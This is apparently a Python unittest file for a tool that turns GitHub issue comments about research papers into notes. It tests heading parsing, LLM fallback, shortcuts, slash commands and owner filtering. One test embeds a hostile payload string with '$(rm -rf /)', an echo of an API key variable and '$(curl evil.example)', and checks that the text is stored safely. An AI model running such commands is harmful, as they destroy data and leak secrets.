"""Tests for M4 reflection intake (scout.notes)."""

from __future__ import annotations

import json
import tempfile
import unittest
from datetime import UTC, datetime
from pathlib import Path
from typing import Any
from unittest.mock import MagicMock

import yaml

from scout.config import load_profile
from scout.llm import GeminiClient
from scout.candidates import build_gap_lane
from scout.notes import handle_issue_comment_event, parse_headings
from scout.sources.arxiv import ArxivClient
from scout.sources.s2 import SemanticScholarClient
from scout.store import read_json, write_json_atomic

SAMPLE_META = {
    "paper_id": "arxiv:2611.27919",
    "title": "SUAF: Spectral Universal Advantage Features",
    "authors": ["Alice RL", "Bob Spectral"],
    "url": "https://arxiv.org/abs/2611.27919",
    "lane": "niche",
    "role": "deep",
    "pick_date": "2026-11-23",
    "expiry_date": "2026-11-25",
    "gap_ids": [],
    "why_picked": "Strong RL theory match.",
}


def _make_event(
    body: str,
    *,
    author: str = "AaditJain11",
    user_type: str = "User",
    action: str = "created",
    issue_state: str = "open",
    labels: list[str] | None = None,
    issue_number: int = 1,
    is_pr: bool = False,
) -> dict[str, Any]:
    meta_json = json.dumps(SAMPLE_META, separators=(",", ":"))
    issue: dict[str, Any] = {
        "number": issue_number,
        "state": issue_state,
        "body": f"<!-- scout:meta {meta_json} -->\n\nPaper body",
        "labels": [{"name": name} for name in (labels or ["scout", "pick", "deep"])],
    }
    if is_pr:
        issue["pull_request"] = {"url": "https://api.github.com/repos/x/y/pulls/1"}
    return {
        "action": action,
        "issue": issue,
        "comment": {
            "body": body,
            "user": {"login": author, "type": user_type},
        },
    }


def _mock_llm_resp(payload: Any) -> MagicMock:
    resp = MagicMock(status_code=200)
    resp.raise_for_status = MagicMock()
    resp.json.return_value = {
        "candidates": [{"content": {"parts": [{"text": json.dumps(payload)}]}}]
    }
    return resp


def _read_front_matter(path: Path) -> tuple[dict[str, Any], str]:
    text = path.read_text(encoding="utf-8")
    _, fm_raw, body = text.split("---", 2)
    return yaml.safe_load(fm_raw), body


class TestNotes(unittest.TestCase):
    def setUp(self) -> None:
        self.profile = load_profile(Path(__file__).resolve().parent.parent / "profile.yaml")
        self.now = datetime(2026, 11, 24, 5, 0, tzinfo=UTC)

    def test_parse_headings_variants(self) -> None:
        res = parse_headings("**Understood:** Spectral decomposition\n\nGaps:\n- Why orthogonal?")
        self.assertIsNotNone(res)
        assert res is not None
        self.assertIn("Spectral decomposition", res.understood)
        self.assertIn("Why orthogonal?", res.gaps_text)

    def test_both_headings_saves_note_seen_stats_and_closes(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            gh = MagicMock()
            session = MagicMock()
            session.post.side_effect = [
                _mock_llm_resp(
                    {
                        "text": "How off-policy proof works",
                        "concept": "off-policy proof",
                        "type": "detail",
                        "queries": ["off-policy proof", "off-policy RL tutorial", "why off-policy"],
                    }
                ),
                _mock_llm_resp([]),
            ]
            llm = GeminiClient(api_key="AQ.test", config=self.profile.llm, session=session)

            event = _make_event("## Understood\n- Eigenfunctions\n\n## Gaps\n- Off-policy proof")
            out = handle_issue_comment_event(
                event, self.profile, repo_root=root, gh_client=gh, llm_client=llm, now=self.now
            )
            self.assertEqual(out.action, "note_saved")
            self.assertEqual(out.note_path, "notes/2026-11-24-2611.27919.md")
            fm, body = _read_front_matter(root / out.note_path)
            self.assertEqual(fm["paper_id"], "arxiv:2611.27919")
            self.assertEqual(fm["issue_number"], 1)
            self.assertEqual(fm["gaps_created"], ["g_1"])
            self.assertFalse(fm["gaps_pending_extraction"])
            self.assertIn("Eigenfunctions", body)
            self.assertIn("Off-policy proof", body)

            seen = read_json(root / "seen.json")
            self.assertEqual(seen[0]["status"], "read")
            stats = read_json(root / "stats.json")
            self.assertEqual(stats[0]["notes"], 1)
            gh.add_comment.assert_called_once()
            gh.close_issue.assert_called_once_with(1)

    def test_missing_headings_uses_lite_llm_and_splits(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            session = MagicMock()
            session.post.side_effect = [
                _mock_llm_resp(
                    {
                        "understood": "I got the successor features intuition.",
                        "gaps": ["How is spectral norm bounded?"],
                    }
                ),
                _mock_llm_resp(
                    {
                        "text": "How spectral norm is bounded",
                        "concept": "spectral norm bound",
                        "type": "detail",
                        "queries": ["spectral norm bound", "spectral RL tutorial", "why bound"],
                    }
                ),
                _mock_llm_resp([]),
            ]
            llm = GeminiClient(api_key="AQ.test", config=self.profile.llm, session=session)

            event = _make_event(
                "I got the successor features intuition, but how is spectral norm bounded?"
            )
            out = handle_issue_comment_event(
                event, self.profile, repo_root=root, llm_client=llm, now=self.now
            )
            self.assertFalse(out.gaps_pending_extraction)
            assert out.note_path is not None
            fm, body = _read_front_matter(root / out.note_path)
            self.assertFalse(fm["gaps_pending_extraction"])
            self.assertIn("spectral norm bounded", body)
            called_url = session.post.call_args_list[0][0][0]
            self.assertIn("gemini-3.5-flash-lite", called_url)

    def test_missing_headings_saves_verbatim_when_llm_fails(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            session = MagicMock()
            session.post.return_value = MagicMock(status_code=503)
            llm = GeminiClient(
                api_key="AQ.test",
                config=self.profile.llm,
                session=session,
                max_http_retries=1,
                sleep_fn=lambda _: None,
            )
            raw = "Great paper on spectral advantages, need to revisit proof of Theorem 2."
            out = handle_issue_comment_event(
                _make_event(raw), self.profile, repo_root=root, llm_client=llm, now=self.now
            )
            self.assertTrue(out.gaps_pending_extraction)
            assert out.note_path is not None
            fm, body = _read_front_matter(root / out.note_path)
            self.assertTrue(fm["gaps_pending_extraction"])
            self.assertIn(raw, body)

    def test_prose_only_no_gap_language(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            session = MagicMock()
            session.post.return_value = _mock_llm_resp({"understood": "Clear paper.", "gaps": []})
            llm = GeminiClient(api_key="AQ.test", config=self.profile.llm, session=session)

            out = handle_issue_comment_event(
                _make_event("Clear paper, everything made sense."),
                self.profile,
                repo_root=root,
                llm_client=llm,
                now=self.now,
            )
            self.assertIn("no gaps", (out.confirmation or "").lower())

    def test_shortcuts_skip_later_and_standalone_no_gaps(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            gh = MagicMock()
            out_skip = handle_issue_comment_event(
                _make_event("  SKIP "), self.profile, repo_root=root, gh_client=gh, now=self.now
            )
            self.assertEqual(out_skip.action, "skip")
            self.assertEqual(read_json(root / "seen.json")[0]["status"], "skipped")
            self.assertEqual(read_json(root / "stats.json")[0]["skipped"], 1)
            self.assertFalse((root / "notes").exists())

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            gh = MagicMock()
            out_later = handle_issue_comment_event(
                _make_event("later"), self.profile, repo_root=root, gh_client=gh, now=self.now
            )
            self.assertEqual(out_later.action, "later")
            self.assertEqual(read_json(root / "queue.json")[0]["paper_id"], "arxiv:2611.27919")
            gh.add_labels.assert_called_once_with(1, ["queued"])
            gh.close_issue.assert_called_once_with(1)

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            out_ng = handle_issue_comment_event(
                _make_event("No Gaps"), self.profile, repo_root=root, now=self.now
            )
            self.assertEqual(out_ng.action, "note_saved")
            assert out_ng.note_path is not None
            fm, body = _read_front_matter(root / out_ng.note_path)
            self.assertTrue(fm["understood_empty"])
            self.assertIn("(no summary written)", body)

    def test_trailing_no_gaps_line(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            out = handle_issue_comment_event(
                _make_event("Solid intuition on spectral features.\nno gaps"),
                self.profile,
                repo_root=root,
                now=self.now,
            )
            self.assertFalse(out.gaps_pending_extraction)
            assert out.note_path is not None
            fm, body = _read_front_matter(root / out.note_path)
            self.assertFalse(fm["understood_empty"])
            self.assertIn("Solid intuition on spectral features.", body)
            self.assertIn("## Gaps\n\n(none)", body)

    def test_malicious_shell_metacharacters_stored_safely(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            payload = (
                "## Understood\n"
                "Tested $(rm -rf /) && `whoami` | echo $GEMINI_API_KEY; 'quote' \"double\"\n\n"
                "## Gaps\n"
                "- What about $(curl evil.example)?"
            )
            out = handle_issue_comment_event(
                _make_event(payload), self.profile, repo_root=root, now=self.now
            )
            assert out.note_path is not None
            text = (root / out.note_path).read_text(encoding="utf-8")
            self.assertIn("$(rm -rf /)", text)
            self.assertIn("$GEMINI_API_KEY", text)

    def test_non_owner_bot_and_pr_ignored_silently(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            gh = MagicMock()
            for ev in (
                _make_event("## Understood\nHi", author="intruder"),
                _make_event("## Understood\nHi", author="AaditJain11", user_type="Bot"),
                _make_event("## Understood\nHi", is_pr=True),
            ):
                out = handle_issue_comment_event(
                    ev, self.profile, repo_root=root, gh_client=gh, now=self.now
                )
                self.assertEqual(out.action, "ignored")
            gh.add_comment.assert_not_called()
            self.assertFalse((root / "notes").exists())

    def test_edited_comment_updates_same_note_without_duplicates(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            out1 = handle_issue_comment_event(
                _make_event("## Understood\nV1 text\n\n## Gaps\n- Gap 1"),
                self.profile,
                repo_root=root,
                now=self.now,
            )
            later = datetime(2026, 11, 25, 5, 0, tzinfo=UTC)
            out2 = handle_issue_comment_event(
                _make_event("## Understood\nV2 updated\n\n## Gaps\n- Gap 2", action="edited"),
                self.profile,
                repo_root=root,
                now=later,
            )
            self.assertEqual(out1.note_path, out2.note_path)
            self.assertEqual(out2.action, "note_updated")
            note_files = list((root / "notes").glob("*.md"))
            self.assertEqual(len(note_files), 1)
            text = note_files[0].read_text(encoding="utf-8")
            self.assertIn("V2 updated", text)
            self.assertNotIn("V1 text", text)
            self.assertEqual(read_json(root / "stats.json")[0]["notes"], 1)

    def test_slash_commands_on_closed_scout_issue(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            write_json_atomic(
                root / "gaps.json",
                [{"id": "g_12", "concept": "InfoNCE", "status": "open"}],
            )
            gh = MagicMock()
            ev_resolve = _make_event(
                "/resolve g_12",
                issue_state="closed",
                labels=["scout", "pick"],
            )
            out = handle_issue_comment_event(
                ev_resolve, self.profile, repo_root=root, gh_client=gh, now=self.now
            )
            self.assertEqual(out.action, "slash_cmd")
            self.assertEqual(read_json(root / "gaps.json")[0]["status"], "addressed")

            ev_promote = _make_event(
                "/promote arxiv:2611.27919",
                issue_state="closed",
                labels=["scout", "pick"],
            )
            out_p = handle_issue_comment_event(
                ev_promote, self.profile, repo_root=root, gh_client=gh, now=self.now
            )
            self.assertEqual(out_p.action, "slash_cmd")
            self.assertIn("Unknown queued paper ID", out_p.confirmation or "")
            gh.close_issue.assert_not_called()



    def test_later_stores_abstract_and_matches_gap_pool(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            ev = _make_event("later")
            ev["issue"]["body"] += (
                "\n\n### Abstract\n\n"
                "We analyze Bellman residual minimization for off-policy stability."
                "\n\n### Related Open Gaps\n\nNone"
            )
            out = handle_issue_comment_event(ev, self.profile, repo_root=root, now=self.now)
            self.assertEqual(out.action, "later")
            queue = read_json(root / "queue.json")
            self.assertIn("Bellman residual minimization", queue[0]["abstract"])

            gaps = [
                {
                    "id": "g_1",
                    "concept": "Bellman residual minimization",
                    "type": "detail",
                    "queries": ["Bellman residual"],
                    "status": "open",
                    "created": "2026-11-24",
                    "times_searched": 0,
                    "picks_triggered": [],
                    "boosted": False,
                }
            ]
            arxiv_sess = MagicMock()
            arxiv_sess.get.return_value = MagicMock(
                status_code=200,
                text='<feed xmlns="http://www.w3.org/2005/Atom"></feed>',
            )
            s2_sess = MagicMock()
            s2_sess.get.return_value = MagicMock(status_code=503)
            cands, _ = build_gap_lane(
                gaps,
                queue,
                ArxivClient(session=arxiv_sess, min_interval_sec=0.0, sleep_fn=lambda _: None),
                SemanticScholarClient(
                    session=s2_sess, min_interval_sec=0.0, max_retries=1, sleep_fn=lambda _: None
                ),
                max_gaps=3,
                now=self.now,
            )
            self.assertTrue(
                any(
                    c.paper_id == "arxiv:2611.27919"
                    and c.source == "queue"
                    and c.tldr == "from your queue"
                    for c in cands
                )
            )


if __name__ == "__main__":
    unittest.main()
